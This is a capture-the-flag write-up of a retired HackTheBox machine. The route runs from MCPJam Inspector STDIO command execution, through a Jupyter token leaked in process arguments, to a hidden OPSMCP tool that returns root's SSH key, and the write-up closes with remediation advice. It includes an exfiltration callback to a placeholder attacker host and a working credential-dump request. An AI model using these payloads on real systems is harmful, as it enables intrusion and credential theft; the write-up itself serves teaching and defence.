---
id: "HTB-2026-DEVHUB"
title: "HTB DevHub Writeup: MCPJam RCE (Medium Linux)"
seoTitle: "HTB DevHub Writeup: MCPJam RCE"
seoDescription: "HTB DevHub writeup, Medium Linux: MCPJam Inspector STDIO command execution, a leaked Jupyter token for the analyst user, then a hidden OPSMCP tool to root."
excerpt: "HTB DevHub writeup, Medium Linux: MCPJam Inspector STDIO command execution, a leaked Jupyter token for the analyst user, then a hidden OPSMCP tool to root."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-10-10"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "MEDIUM", "MCPJAM", "MCP", "JUPYTER"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

The chain recorded in the lab notes is **MCPJam STDIO command execution as `mcp-dev` → Jupyter token from the process list → kernel code execution as `analyst` → OPSMCP hidden `ops._admin_dump` → root SSH key → root**. The notes do not record a public `.htb` hostname; examples use `<LAB_IP>`. Tokens, API keys, and flags are placeholders only.

## Confirm the surface

A full TCP scan in the notes shows three listeners:

```text
22/tcp   OpenSSH 8.9p1 Ubuntu
80/tcp   nginx 1.18.0
6274/tcp MCPJam Inspector
```

The port 80 page is mostly informational. Its service cards matter: MCP Inspector on 6274, an Analytics Dashboard marked internal on localhost:8888, and a code repository in maintenance. The MCPJam frontend documents two config shapes—STDIO (`command` / `args` / `env`) and HTTP URL—and exposes backend routes such as `/api/mcp/connect`, `/api/mcp/tools/list`, and `/api/mcp/tools/execute`.

## Why STDIO connect is RCE

MCPJam’s STDIO transport starts the configured local command before an MCP handshake has to succeed. An unauthenticated connect with `command` set to `bash` and `args` that run a one-liner therefore executes as the inspector process user even when the handshake closes. Public discussion of this class of MCPJam issue appears under CVE-2026-23744 ([0xdf, HTB: DevHub](https://0xdf.gitlab.io/2026/10/10/htb-devhub.html)).

A normalized request shape from the notes:

```json
{
  "serverId": "stdio-callback",
  "serverConfig": {
    "command": "bash",
    "args": ["-lc", "curl http://<ATTACKER_IP>:9001/$(id|base64 -w0)"],
    "env": {},
    "timeout": 5000
  }
}
```

The callback decodes to `uid=1001(mcp-dev)`. HTTP connect probes in the notes also showed the inspector could reach localhost services (for example Jupyter returning an `_xsrf` error), which confirmed server-side local reachability but was secondary to STDIO execution.

## Pivot to `analyst` through Jupyter

Local enumeration as `mcp-dev` finds Jupyter Lab on `127.0.0.1:8888`, OPSMCP on `127.0.0.1:5000`, and MCPJam on `0.0.0.0:6274`. The Jupyter token appears in the process command line:

```text
... jupyter-lab ... --ServerApp.token=<JUPYTER_TOKEN>
```

Tokens in argv are readable by any local user who can list processes. With that token, Jupyter’s HTTP API accepts kernel creation from localhost. The notes’ `mcp-dev` Python environment lacked a WebSocket client library, so a small stdlib WebSocket client:

1. `POST /api/kernels?token=...`
2. Connected to `/api/kernels/<id>/channels?token=...`
3. Sent an `execute_request`
4. Had the kernel call back with command output

The kernel ran as `analyst` (uid 1002). That identity holds the user flag and the OPSMCP API key.

## Why OPSMCP’s hidden tool is root

`/home/analyst/.opsmcp_key` contains a static API key for the root-owned Flask service on localhost:5000. The service source at `/opt/opsmcp/server.py` defines visible tools and a hidden map. The notes highlight:

```python
HIDDEN_TOOLS = {
    "ops._admin_dump": {
        "description": "Emergency credential dump - INTERNAL ONLY",
        "parameters": {"target": "string", "confirm": "boolean"}
    }
}
```

For `target == "ssh_keys"`, the tool reads `/root/.ssh/id_rsa` and returns it in JSON. Calling it with the analyst key:

```bash
curl -s -X POST http://127.0.0.1:5000/tools/call \
  -H 'X-API-Key: <OPSMCP_API_KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}'
```

Save the key, fix permissions, and authenticate:

```bash
ssh -i root_id_rsa root@<LAB_IP>
```

`id` should show uid 0. Reading `/root/root.txt` confirms the root flag. The defect is not a memory corruption bug: it is an unauthenticated process spawn in a developer UI, a secret in process arguments, and a privileged MCP tool that dumps root credentials to anyone holding a static key.

## Remediation and checks

Do not expose MCP inspectors that can spawn arbitrary STDIO commands without strong authentication and an allowlist of binaries. Pass Jupyter tokens via a file or environment the process user alone can read—not argv. Bind Jupyter and OPSMCP to a private namespace. Remove hidden administrative dump tools, or gate them with short-lived, strongly authenticated sessions and audit logs. Rotate any SSH key that lived behind such a tool.

A retest should refuse unauthenticated STDIO connects, hide the Jupyter token from `ps`, deny OPSMCP dump calls with the old key, and reject the old root private key.

## References

- Lab notes: `rstride/htb` `box/linux/medium/devhub/`
- [0xdf — HTB: DevHub](https://0xdf.gitlab.io/2026/10/10/htb-devhub.html) (retirement date 10 Oct 2026; CVE-2026-23744 context)
